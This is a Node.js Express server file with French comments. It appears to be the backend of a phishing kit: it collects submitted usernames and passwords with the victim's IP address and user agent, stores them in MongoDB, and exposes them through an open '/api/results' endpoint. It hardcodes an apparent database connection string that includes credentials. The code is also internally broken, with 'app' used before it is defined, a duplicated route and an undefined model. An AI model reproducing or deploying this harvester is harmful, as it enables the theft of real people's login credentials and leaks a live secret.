const express = require('express');
const mongoose = require('mongoose');
const cors = require('cors');
const rateLimit = require('express-rate-limit');
const { body, validationResult } = require('validator');
const helmet = require('helmet');

require('dotenv').config();
// Sécurité Headers
app.use(helmet());

// Rate Limiting (max 10 requêtes/minute par IP)
const limiter = rateLimit({
  windowMs: 1 * 60 * 1000, // 1 minute
  max: 10,
  message: { error: "Trop de requêtes, réessayez plus tard." }
});
app.use('/api/', limiter);

// Validation des entrées
app.post("/api/collect", async (req, res) => {
  const { u, p } = req.body;

  // Contrôle basique
  if (!u || typeof u !== 'string' || u.length < 3 || u.length > 32) {
    return res.status(400).json({ ok: false, error: "Nom d'utilisateur invalide" });
  }

  if (!p || typeof p !== 'string' || p.length < 4) {
    return res.status(400).json({ ok: false, error: "Mot de passe trop court" });
  }

  try {
    // Sauvegarde
    const entry = new PhishingAttempt({ username: u, password: p });
    await entry.save();
    res.json({ ok: true, id: entry._id });
  } catch (err) {
    console.error("Erreur DB :", err);
    res.status(500).json({ ok: false, error: "Erreur serveur" });
  }
});

const app = express();

// Middleware
app.use(express.json());
app.use(cors());
app.use(express.static('public'));

// Connexion MongoDB
mongoose.connect("mongodb+srv://nrcmail2612_db_user:GkC7DWI22pyA4lyB@cluster.ybyjivf.mongodb.net/?appName=CLUSTER")
  .then(() => console.log('✅ Connecté à MongoDB Atlas'))
  .catch(err => console.error('❌ Erreur MongoDB:', err));

// Schéma de données
const credentialSchema = new mongoose.Schema({
  username: String,
  password: String,
  userAgent: String,
  ip: String,
  timestamp: { type: Date, default: Date.now }
});

const Credential = mongoose.model('Credential', credentialSchema);

// Endpoint de collecte
app.post('/api/collect', async (req, res) => {
  try {
    const { u, p } = req.body;
    const userAgent = req.get('User-Agent');
    const ip = req.ip || req.connection.remoteAddress;
    
    const credential = new Credential({
      username: u,
      password: p,
      userAgent: userAgent,
      ip: ip
    });
    
    await credential.save();
    console.log('📥 Données reçues et sauvegardées');
    res.status(200).json({ message: 'Success' });
  } catch (error) {
    console.error('❌ Erreur:', error);
    res.status(500).json({ error: 'Failed to save' });
  }
});

// Endpoint pour voir les résultats (pour tests)
app.get('/api/results', async (req, res) => {
  try {
    const credentials = await Credential.find().sort({ timestamp: -1 }).limit(50);
    res.json(credentials);
  } catch (error) {
    res.status(500).json({ error: 'Failed to fetch' });
  }
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, '0.0.0.0', () => {
  console.log(`🚀 Serveur démarré sur le port ${PORT}`);
});